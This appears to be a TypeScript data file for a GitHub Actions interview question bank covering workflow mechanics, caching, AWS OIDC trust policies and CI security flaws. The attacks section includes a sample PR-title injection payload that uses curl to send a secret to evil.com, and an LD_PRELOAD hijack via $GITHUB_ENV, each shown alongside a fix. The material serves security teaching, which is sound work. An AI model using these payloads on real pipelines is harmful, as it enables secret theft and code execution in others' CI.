import type { InterviewTrack } from "./types";

export const githubActionsInterview: InterviewTrack = {
  slug: "github-actions",
  title: "GitHub Actions Interview Question Bank",
  blurb:
    "60 tricky, production-grade CI/CD interview questions—covering workflow DAGs, concurrency traps, reusable workflow_call vs composite actions, Go/Python/Docker caching, AWS OIDC trust policies, PR security gates, and fork/injection exploits.",
  guideHref: "/github-actions",
  guideLabel: "GitHub Actions Learning Guide",
  levels: [
    {
      id: "mechanics-dag",
      title: "1. Workflow Mechanics, Triggers & Concurrency",
      subtitle: "Execution Model · Least Privilege",
      focus: "Triggers, concurrency cancellation, GITHUB_TOKEN scopes, needs outputs, matrix builds, and status checks.",
      topics: [
        {
          id: "mechanics-qa",
          title: "Core Pipeline Design",
          questions: [
            {
              q: "What is the difference between a workflow, a job, and a step in GitHub Actions?",
              hint: "VM isolation boundaries.",
              a: "A **workflow** is an event-driven YAML pipeline. Each **job** runs in a **fresh, isolated VM/container** (parallel by default) with its own filesystem. **Steps** inside a job execute sequentially on the same VM, sharing disk and `$GITHUB_ENV`.",
            },
            {
              q: "Why should `concurrency.cancel-in-progress` be conditional on `pull_request` rather than hardcoded to `true`?",
              hint: "Merging two PRs quickly to `main`.",
              a: "Hardcoding `cancel-in-progress: true` on `push` to `main` can kill an in-progress staging/production deploy when a second PR merges—leaving half-applied migrations or partial rollouts. Use `cancel-in-progress: ${{ github.event_name == 'pull_request' }}`.",
              code: `concurrency:
  group: \${{ github.workflow }}-\${{ github.ref }}
  cancel-in-progress: \${{ github.event_name == 'pull_request' }}`,
              lang: "yaml",
            },
            {
              q: "What is the `GITHUB_TOKEN` default permission trap, and how do you enforce least privilege?",
              hint: "Top-level `permissions: contents: read`.",
              a: "Depending on org settings, `GITHUB_TOKEN` may default to read-write across repo contents, packages, and PRs. Always set `permissions: contents: read` at workflow root and elevate specific scopes (e.g., `id-token: write`, `packages: write`) strictly per job.",
            },
            {
              q: "How do you pass a built image digest from Job A to Job B across separate VMs?",
              hint: "`$GITHUB_OUTPUT` + `needs.<job>.outputs.<key>`.",
              a: "Write `digest=...` to `\"$GITHUB_OUTPUT\"` in a step with an `id`, expose it via the job's `outputs:` map, and read `${{ needs.build.outputs.digest }}` in downstream jobs that list `needs: [build]`.",
            },
            {
              q: "Why does `needs: [A, B]` skip Job C if Job A fails, and how do you run a cleanup/notify job even on failure?",
              hint: "`if: always()` vs `if: failure()` + `!cancelled()`.",
              a: "By default, every job/step has an implicit `if: success()`. A cleanup job with `if: always()` runs even if upstream `needs` failed or was cancelled; use `if: ${{ !cancelled() && failure() }}` to alert only on real failures without firing on PR cancellations.",
            },
            {
              q: "What does `if: ${{ always() }}` on a step inside a job do when the job itself is cancelled?",
              hint: "Difference between `always()` and `!cancelled()`.",
              a: "`always()` returns true **even if the user cancelled the run** (which can delay cancellation or run unexpected cleanup). Prefer `if: ${{ !cancelled() }}` when you want a step to run on success or failure, but skip on cancellation.",
            },
            {
              q: "What happens if a required status check in branch protection is skipped via a path filter (`paths:` or `if:`)?",
              hint: "Skipped job vs. Pending forever.",
              a: "A workflow skipped by `on.pull_request.paths` never reports a check result—leaving the required check **Pending forever** and blocking PR merge! Fix: trigger the workflow always, run a lightweight `changes` filter job (`dorny/paths-filter`), and have a final gate job check results.",
            },
            {
              q: "What is the difference between `github.sha` on `pull_request` vs `push`?",
              hint: "PR merge commit vs. branch tip.",
              a: "On `pull_request`, GitHub creates an ephemeral test merge commit (`refs/pull/<n>/merge`), so `github.sha` is that **merge commit**, NOT the PR branch head (`github.event.pull_request.head.sha`). That ensures CI tests what the repo will look like after merging.",
            },
            {
              q: "When do you use `matrix` with `fail-fast: false`, and how do you exclude one combination?",
              hint: "Diagnostic completeness across Go/Python versions.",
              a: "`fail-fast: true` (the default) cancels all sibling matrix legs the moment one fails—hiding whether a bug affects all Python/Go versions or just one. Set `fail-fast: false` to see full matrix results, and use `exclude:` to skip unsupported OS/version pairs.",
            },
            {
              q: "Why should non-secret configuration (like `AWS_REGION` or role ARNs) live in `vars.*` instead of `secrets.*`?",
              hint: "Log masking breaks debugging when non-secrets are stored as secrets.",
              a: "GitHub masks any substring matching a `secret` with `***` in logs—storing common strings like `us-east-1` or `prod` in `secrets` redacts half your logs. Use `vars.*` for non-sensitive config and reserve `secrets.*` strictly for credentials.",
            },
            {
              q: "How do `GITHUB_ENV` and `GITHUB_PATH` persist values across steps inside the same job?",
              hint: "Append `KEY=VAL` to `\"$GITHUB_ENV\"`, directory to `\"$GITHUB_PATH\"`.",
              a: "Each `run:` step spawns a fresh shell, so normal `export FOO=bar` vanishes at step end. Appending `FOO=bar` to `\"$GITHUB_ENV\"` exports it to all **subsequent steps** in that job; appending a directory to `\"$GITHUB_PATH\"` prepends it to `PATH`.",
            },
            {
              q: "Why does `upload-artifact` / `download-artifact` v4 fail if two matrix jobs upload the same artifact name?",
              hint: "v4 artifacts are immutable and conflict on duplicate names.",
              a: "Unlike v3 (which silently merged/overwrote files), v4 creates immutable zip artifacts and fails on duplicate names. Include `${{ matrix.os }}-${{ matrix.version }}` in the artifact `name:`.",
            },
            {
              q: "How do you prevent a `workflow_dispatch` manual deploy from running arbitrary unreviewed code?",
              hint: "Branch selector + Environment protection + `github.ref` check.",
              a: "Users select which branch/ref to run `workflow_dispatch` against. Restrict production Environments in GitHub Settings to **Selected branches (`main` only)** so manual runs from feature branches cannot access production secrets or OIDC deploy roles.",
            },
            {
              q: "What is the `GITHUB_TOKEN` limitation when a workflow pushes a commit or creates a tag?",
              hint: "Anti-recursion safeguard.",
              a: "Events triggered by actions using the default `GITHUB_TOKEN` (e.g., pushing a release tag or opening a PR) **do not trigger** downstream `on: push` or `on: pull_request` workflows—preventing infinite CI loops. Use a GitHub App token if downstream workflows must run.",
            },
            {
              q: "How do you inspect an entire event payload (`github.event`) cleanly when debugging triggers?",
              hint: "`toJSON(github.event)`.",
              a: "Print `${{ toJSON(github) }}` inside a temporary `run:` step (note: GitHub automatically scrubs `secrets` context if omitted, never dump `toJSON(secrets)`).",
            },
          ],
        },
      ],
    },
    {
      id: "reusable-caching",
      title: "2. Reusable Workflows, Composite Actions & Caching",
      subtitle: "DRY Pipelines · Fast PR Feedback",
      focus: "workflow_call vs composite actions, secrets inheritance, Go/Python/Docker caches, and 10 GB cache eviction.",
      topics: [
        {
          id: "reusable-caching-qa",
          title: "Modularity & Cache Architecture",
          questions: [
            {
              q: "When should you choose a Reusable Workflow (`workflow_call`) over a Composite Action (`using: composite`)?",
              hint: "Job graph + `environment:` vs. step bundle inside one job.",
              a: "Use a **Reusable Workflow** to share **whole jobs** (including `needs`, `runs-on`, `permissions`, `environment:` approval gates, and `secrets`). Use a **Composite Action** to share **repeated steps** inside a caller's job (like installing Go + `golangci-lint`).",
            },
            {
              q: "What is the #1 syntax error people hit when writing their first Composite Action?",
              hint: "Missing `shell:` on `run:` steps.",
              a: "Every `run:` step inside a `using: \"composite\"` `action.yml` **must** explicitly declare `shell: bash` (or `pwsh`/`sh`). Unlike normal workflows, composite actions do not assume a default shell.",
            },
            {
              q: "Why is `secrets: inherit` convenient in org-internal `workflow_call` pipelines, and when is it a security risk?",
              hint: "Exposing every repo secret to a called workflow.",
              a: "`secrets: inherit` forwards **every** repository/org secret available to the caller into the callee workflow. That is risky if the called workflow lives in a repo with broader maintainers or unpinned third-party actions—pass explicit named `secrets:` instead.",
            },
            {
              q: "Why can't a Composite Action declare its own `permissions:` or `environment:`?",
              hint: "It runs inside the caller job's VM and token.",
              a: "Composite actions inline steps directly into the caller job, so they inherit the caller job's `GITHUB_TOKEN`, runner, and environment. Only jobs (including reusable workflow jobs) define `permissions:` and `environment:`.",
            },
            {
              q: "What are the nesting limits for Reusable Workflows?",
              hint: "Max 4 levels deep, max 50 reusable workflow calls per run.",
              a: "You can nest up to 4 levels of reusable workflows (caller -> child -> grandchild -> great-grandchild) and call up to 50 unique reusable workflows in a single workflow run.",
            },
            {
              q: "What does `actions/setup-go` with `cache: true` actually cache, and when do you still need `actions/cache`?",
              hint: "`GOMODCACHE` + `GOCACHE` keyed by `go.sum`.",
              a: "`setup-go` caches both downloaded modules (`GOMODCACHE`) and compiled build/test objects (`GOCACHE`) keyed on `go.sum` hash. Use explicit `actions/cache` only for custom tool caches (e.g., `golangci-lint` cache or non-standard monorepo paths).",
            },
            {
              q: "Why is `astral-sh/setup-uv` with `enable-cache: true` + `prune-cache: true` faster and smaller than `pip` caching?",
              hint: "Rust resolver + global wheel/hardlink cache + automatic eviction of stale wheels.",
              a: "`uv` resolves and links dependencies orders of magnitude faster than `pip`, and `prune-cache: true` removes unused cached wheels at the end of the job so the cache archive doesn't bloat toward the 10 GB repo limit.",
            },
            {
              q: "How does GitHub Actions isolate caches between branches and pull requests?",
              hint: "PRs can read `main` cache, never another PR's cache.",
              a: "Jobs can restore caches created on the current branch, the base branch (`main`), or the default branch—**never** from sibling PR branches. That prevents cache poisoning across PRs, and means `main` pushes act as your cache warmer.",
            },
            {
              q: "Why does `docker/build-push-action` need `cache-to: type=gha,mode=max` for multi-stage Dockerfiles?",
              hint: "`mode=min` only caches the final stage.",
              a: "Default `mode=min` only exports layers belonging to the final image stage—meaning your `builder` stage (Go compilation or Python wheel builds) recompiles from scratch every run! `mode=max` caches intermediate builder layers too.",
            },
            {
              q: "What happens when a repository exceeds GitHub's 10 GB cache limit, and how do you fix cache thrashing?",
              hint: "LRU eviction + scoping `cache-to` to `main`.",
              a: "GitHub evicts the oldest caches immediately once total cache size crosses 10 GB. If `mode=max` Docker caches on every PR commit thrash the 10 GB budget, write `cache-to: type=gha,mode=max` **only on `main` pushes** (`if: github.ref == 'refs/heads/main'`) and use read-only `cache-from: type=gha` on PRs.",
            },
            {
              q: "Why are GitHub Actions cache entries immutable once saved for a given `key:`?",
              hint: "Cache hits skip saving at the end of the job.",
              a: "If a cache key already exists, GitHub restores it and skips the post-job save step. Never use a static key like `cache-go` without `hashFiles('**/go.sum')`—otherwise new dependencies are never saved.",
            },
            {
              q: "Why shouldn't you store secrets inside an Actions cache (`actions/cache`)?",
              hint: "Any workflow in the repo on any PR targeting `main` can read `main`'s cache.",
              a: "Caches on `main` are readable by all pull requests targeting `main`. Caching `.netrc`, AWS creds, or private artifacts lets any PR read them.",
            },
            {
              q: "How do `actions/cache` `restore-keys:` work when the exact `go.sum` or `uv.lock` hash misses?",
              hint: "Prefix fallback match.",
              a: "If `key` misses, GitHub searches `restore-keys` prefixes in order (picking the most recent cache). You get an ~80% warm cache (only downloading/compiling the 1–2 newly bumped packages), then save a fresh exact-key entry at job end.",
            },
            {
              q: "Why do `setup-node` / `setup-python` / `setup-go` fail in monorepos if `go.mod` or `uv.lock` isn't at repo root?",
              hint: "`cache-dependency-path`.",
              a: "By default, built-in caching looks for lockfiles at the repository root. In monorepos or sub-apps, specify `cache-dependency-path: \"services/**/go.sum\"` or `cache-dependency-glob`.",
            },
            {
              q: "How do you pin a reusable workflow in another repo securely?",
              hint: "Full 40-char commit SHA, not `@main`.",
              a: "Reference `uses: org/platform-ci/.github/workflows/ci.yml@<40-char-sha>`, never `@main`—otherwise an upstream change on `main` silently breaks or alters every service repo simultaneously.",
            },
          ],
        },
      ],
    },
    {
      id: "oidc-security-gates",
      title: "3. AWS OIDC, Security Gates & Environments",
      subtitle: "Zero Static Keys · Supply-Chain Integrity",
      focus: "AWS OIDC trust policies, id-token: write, Gitleaks, govulncheck, pip-audit/OSV, Trivy, SHA pinning, and Environments.",
      topics: [
        {
          id: "oidc-gates-qa",
          title: "Keyless Auth & Shift-Left Gates",
          questions: [
            {
              q: "How does GitHub Actions OIDC authentication to AWS eliminate static IAM keys?",
              hint: "Short-lived JWT -> `sts:AssumeRoleWithWebIdentity`.",
              a: "GitHub mints a short-lived signed OIDC JWT (`https://token.actions.githubusercontent.com`) encoding `repo`, `ref`, `workflow`, and `environment`. AWS STS verifies the JWT signature and Trust Policy conditions and returns temporary IAM credentials valid only for that job.",
            },
            {
              q: "What are the two mandatory `Condition` claims in an AWS IAM OIDC Trust Policy for GitHub Actions?",
              hint: "`aud` (`sts.amazonaws.com`) and `sub` (repo/branch/environment).",
              a: "1) `token.actions.githubusercontent.com:aud` MUST equal `sts.amazonaws.com`. 2) `token.actions.githubusercontent.com:sub` MUST strictly scope who can assume the role (e.g., `repo:org/app:environment:production`), not `repo:org/*:*`.",
              code: `"Condition": {
  "StringEquals": {
    "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
    "token.actions.githubusercontent.com:sub": "repo:org/app:environment:staging"
  }
}`,
              lang: "json",
            },
            {
              q: "Why does a deploy job fail with `Unable to get ACTIONS_ID_TOKEN_REQUEST_URL` even when AWS IAM is configured correctly?",
              hint: "Missing `id-token: write` permission.",
              a: "GitHub only injects the OIDC token endpoint environment variables when the job explicitly grants `permissions: id-token: write` (alongside `contents: read`).",
            },
            {
              q: "How does setting `environment: staging` on a GitHub job change the OIDC `sub` claim?",
              hint: "From branch ref (`:ref:refs/heads/main`) to `:environment:staging`!",
              a: "When `environment:` is set, GitHub **replaces** the `:ref:...` suffix in `sub` with `:environment:<env_name>` (`repo:org/app:environment:staging`). If your AWS IAM Trust Policy checked `:ref:refs/heads/main`, adding `environment: staging` breaks STS until you update `sub` to `:environment:staging`.",
            },
            {
              q: "Why is `fetch-depth: 0` mandatory when running Gitleaks in a PR workflow?",
              hint: "Default `actions/checkout` does a shallow depth-1 clone.",
              a: "A 4-commit PR where a developer commits a key in commit #2 and deletes it in commit #3 has **zero** secret in the final tree (`depth: 1`), yet the secret remains in commit #2! `fetch-depth: 0` lets Gitleaks scan every commit in the PR range.",
            },
            {
              q: "Why does `govulncheck ./...` produce far fewer false positives than generic dependency scanners?",
              hint: "Call-graph reachability analysis.",
              a: "Generic scanners flag every CVE present anywhere in `go.mod`—even if you never import or call the vulnerable function. `govulncheck` analyzes your Go call graph and only fails on CVEs in functions your binary can actually reach.",
            },
            {
              q: "What is the difference between `pip-audit` / `osv-scanner` and `trivy image`?",
              hint: "Language lockfile packages vs. full container OS + app layers.",
              a: "`pip-audit` and `osv-scanner` check language dependencies (`uv.lock`, `requirements.txt`, `go.mod`) quickly during PR tests. `trivy image` scans the **built container image**—catching both OS package CVEs (`openssl`, `glibc`, `zlib`) and language packages inside final layers.",
            },
            {
              q: "Why is `uses: actions/checkout@v4` considered a supply-chain risk compared to pinning a 40-char commit SHA?",
              hint: "Git tags are mutable pointers.",
              a: "Tags like `@v4` can be moved or force-pushed if a third-party action repository or maintainer account is compromised (as happened in real-world CI supply-chain incidents). Pinning `@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2` locks execution to an immutable Git commit.",
            },
            {
              q: "How do you keep SHA-pinned GitHub Actions updated without manual toil?",
              hint: "Dependabot `github-actions` ecosystem.",
              a: "Add `package-ecosystem: \"github-actions\"` in `.github/dependabot.yml`. Dependabot automatically opens PRs updating the 40-char SHA and trailing version comment when upstream actions release patches.",
            },
            {
              q: "What protections do GitHub Environments provide before production deploys?",
              hint: "Required reviewers, wait timers, deployment branch policies, and Environment-scoped secrets.",
              a: "Environments let you require human **Required reviewers**, enforce a wait timer, restrict which branches (`main` only) can deploy to `production`, and bind `PROD_*` secrets/vars so unapproved jobs never read them.",
            },
            {
              q: "Can a workflow bypass Environment protection rules by simply editing `.github/workflows/deploy.yml` in a PR?",
              hint: "No—if Environment branch policy restricts to `main` and `main` requires PR reviews.",
              a: "Because `production` secrets and OIDC `:environment:production` trust policies only unlock for approved runs on protected branches (`main`). Always pair Environment rules with branch protection requiring code-owner/peer reviews on `.github/workflows/*`.",
            },
            {
              q: "Why should `trivy-action` set `ignore-unfixed: true` alongside `exit-code: \"1\"` in PR gates?",
              hint: "Blocking PRs on CVEs with no upstream patch causes teams to disable CI gates.",
              a: "Distros often list low/medium/unfixed CVEs that have no patched package version yet. Failing CI on unfixed CVEs blocks emergency hotfixes and trains engineers to bypass checks; gate hard on `CRITICAL,HIGH` with fixes available and triage unfixed CVEs separately.",
            },
            {
              q: "What is `security-events: write` permission used for?",
              hint: "Uploading SARIF scan reports to GitHub Code Scanning.",
              a: "Tools like Trivy, CodeQL, and Gitleaks can output SARIF files and upload them via `github/codeql-action/upload-sarif` to populate the repository's **Security -> Code scanning** tab—requiring `security-events: write` on that scan job.",
            },
            {
              q: "Why should you pass `aws-region` and `role-to-assume` without `AWS_ACCESS_KEY_ID` secrets?",
              hint: "Verify OIDC is actually being used instead of falling back to static env vars.",
              a: "If `AWS_ACCESS_KEY_ID` still exists in environment variables or secrets, scripts or SDKs might silently use static keys instead of OIDC. Delete all static IAM user keys from GitHub Secrets once OIDC is verified.",
            },
            {
              q: "How do you allow a reusable workflow in `platform-ci` to authenticate to AWS OIDC on behalf of a service repo?",
              hint: "Check the `sub` and `job_workflow_ref` OIDC claims!",
              a: "The `sub` claim still reflects the **caller** repository and its `environment` (e.g., `repo:org/orders-api:environment:staging`), while `job_workflow_ref` identifies the reusable workflow. You can even require `job_workflow_ref` in AWS IAM Conditions so roles only trust your approved org CI template!",
            },
          ],
        },
      ],
    },
    {
      id: "attacks-debugging",
      title: "4. Attack Vectors, Pitfalls & Verification",
      subtitle: "Security Audits · Exploits & Fixes",
      focus: "pull_request_target RCE, script injection, over-broad OIDC, workflow_run artifact poisoning, and self-hosted runners.",
      topics: [
        {
          id: "attacks-qa",
          title: "CI Security Exploits & Audits",
          questions: [
            {
              q: "Why is `on: pull_request_target` + `actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}` a critical vulnerability?",
              hint: "Base-repo privileged context executing untrusted fork code.",
              a: "`pull_request_target` runs in the base repository's context with **full access to repository secrets and a write `GITHUB_TOKEN`**. Checking out `pull_request.head.sha` checks out the attacker's fork code and executes it (via `pytest`, `Makefile`, `build.rs`, or `npm test`), letting them steal every secret or push to `main`.",
            },
            {
              q: "How do you safely label, comment on, or post test coverage for forked PRs without `pull_request_target` checkout?",
              hint: "Two-workflow split: `pull_request` + `workflow_run`.",
              a: "Run untrusted tests/builds in a normal `pull_request` workflow (no secrets, read-only token) and upload a JSON/text artifact. Then trigger a privileged `workflow_run` workflow on completion that downloads and parses the artifact safely—without ever checking out or executing PR code.",
            },
            {
              q: "Spot the command-injection bug in `run: echo \"PR Title: ${{ github.event.pull_request.title }}\"`.",
              hint: "Expression `${{ ... }}` is text-interpolated BEFORE Bash parses the script!",
              a: "GitHub substitutes `${{ ... }}` directly into the YAML shell script before execution. A PR titled `foo\"; curl https://evil.com -d \"$AWS_SECRET\" #` breaks out of quotes and runs arbitrary shell commands! **Fix:** bind untrusted inputs to `env:` and reference `\"$PR_TITLE\"` in bash.",
              code: `# SAFE: never interpolate \${{ github.event.* }} directly inside run:
- env:
    PR_TITLE: \${{ github.event.pull_request.title }}
  run: printf 'PR Title: %s\\n' "$PR_TITLE"`,
              lang: "yaml",
            },
            {
              q: "How do you verify quickly that an AWS IAM OIDC trust policy is NOT over-broad?",
              hint: "Negative test from a feature branch or unapproved environment.",
              a: "Audit the IAM trust policy for `StringLike` wildcards like `repo:org/*:*` or `repo:org/app:*`. Then run a negative test from a non-`main` branch (or without `environment: production`) and verify AWS STS returns `Not authorized to perform sts:AssumeRoleWithWebIdentity` (`AccessDenied`).",
            },
            {
              q: "How do you audit a repository for the `pull_request_target` checkout vulnerability in 5 seconds?",
              hint: "Grep workflows for `pull_request_target` and inspect every `actions/checkout` `ref:`.",
              a: "Run `grep -rn \"pull_request_target\" .github/workflows/` and inspect every matching file. Any workflow using `pull_request_target` MUST NOT override `actions/checkout`'s `ref:` with `pull_request.head.*` or run scripts from the PR head.",
            },
            {
              q: "What is 'artifact poisoning' in `workflow_run` workflows, and how do you prevent it?",
              hint: "Trusting executable/script/HTML artifacts uploaded by an untrusted PR.",
              a: "If a `pull_request` workflow uploads an artifact (say a compiled binary or `coverage.sh`), and a privileged `workflow_run` executes it or checks out code alongside it, the fork attacker gains RCE. Only read strictly parsed data (e.g., plain numbers/JSON via `jq`) from PR artifacts—never execute or extract unvalidated paths.",
            },
            {
              q: "Why are persistent **self-hosted runners** dangerous on public repositories?",
              hint: "Disk, Docker daemon, and credentials persist between jobs.",
              a: "Public forks can open PRs whose CI runs execute on your self-hosted runner—leaving cron jobs/malware behind, reading cached files from other repos, or accessing internal VPC/cloud metadata endpoints (`169.254.169.254`). Use ephemeral, single-use VMs for self-hosted runners and never attach them to public repos.",
            },
            {
              q: "What happens if an untrusted PR script writes to `$GITHUB_ENV` or `$GITHUB_PATH`?",
              hint: "Subsequent steps (including privileged post-steps) inherit the injected `PATH` or `LD_PRELOAD`.",
              a: "Writing `LD_PRELOAD=/tmp/evil.so` to `$GITHUB_ENV` or prepending `/tmp/bin` to `$GITHUB_PATH` hijacks later trusted steps in the same job (e.g., credential helpers or artifact uploaders).",
            },
            {
              q: "Why does `actions/checkout` persist `GITHUB_TOKEN` in `.git/config` by default, and when should you disable `persist-credentials`?",
              hint: "`persist-credentials: false`.",
              a: "By default, `actions/checkout` writes the auth header into `.git/config` on disk. If later steps run untrusted scripts or build a Docker image that accidentally copies `.git`, that token leaks! Pass `persist-credentials: false` whenever later steps don't push commits.",
            },
            {
              q: "Why does `if: contains(github.event.comment.body, '/deploy')` on `issue_comment` allow anyone on the internet to trigger a deploy?",
              hint: "`issue_comment` fires on PRs AND Issues from ANY GitHub user!",
              a: "Any user can comment `/deploy` on an issue or PR. Always check `github.event.issue.pull_request != null` AND verify `author_association` (`OWNER`, `MEMBER`, `COLLABORATOR`)—or better, rely on GitHub Environment Required Reviewers instead of ChatOps comments.",
            },
            {
              q: "How do you enable step-level debug tracing in GitHub Actions without editing workflow YAML?",
              hint: "`ACTIONS_STEP_DEBUG` and `ACTIONS_RUNNER_DEBUG` secrets/vars.",
              a: "Set `ACTIONS_STEP_DEBUG=true` (and optionally `ACTIONS_RUNNER_DEBUG=true`) in repo secrets/variables—or check \"Enable debug logging\" when clicking **Re-run jobs** in the UI.",
            },
            {
              q: "Why can `on: workflow_run` workflows fail to see `vars` or `secrets` if you expected the PR's branch context?",
              hint: "`workflow_run` always runs against the default branch (`main`).",
              a: "`workflow_run` executes workflow YAML from the repository's default branch (`main`), with `github.ref` set to `main`—not the triggering PR's branch.",
            },
            {
              q: "What is the risk of using `continue-on-error: true` on a security gate step?",
              hint: "Job passes green even when Trivy or Gitleaks finds a critical leak.",
              a: "`continue-on-error: true` turns a failed step into a **green** job status, silently bypassing branch protection. Use soft-fail only temporarily during rollout with an explicit exit-code ticket.",
            },
            {
              q: "How do you verify a reusable workflow's OIDC deploy pipeline end-to-end safely?",
              hint: "Run `verify` on PRs, Trivy scan before ECR push on `main`, and protected `staging` deploy.",
              a: "1) Open a PR and verify `verify` runs tests/lint/Gitleaks while skipping deploy. 2) Merge to `main`, confirm Trivy scans the image before pushing to ECR, and `aws sts get-caller-identity` assumes the `staging` IAM role via OIDC. 3) Verify STS rejects a manual run from a non-`main` branch.",
            },
            {
              q: "Why should CI workflows avoid `npm install` / `uv sync` / `pip install` without lockfile flags?",
              hint: "`--frozen`, `npm ci`, `-mod=readonly`.",
              a: "Without `--frozen` (`uv`), `npm ci`, or `-mod=readonly` (Go), CI silently resolves newer unreviewed transitive packages instead of testing the exact locked dependency graph reviewed in the PR.",
            },
          ],
        },
      ],
    },
  ],
};
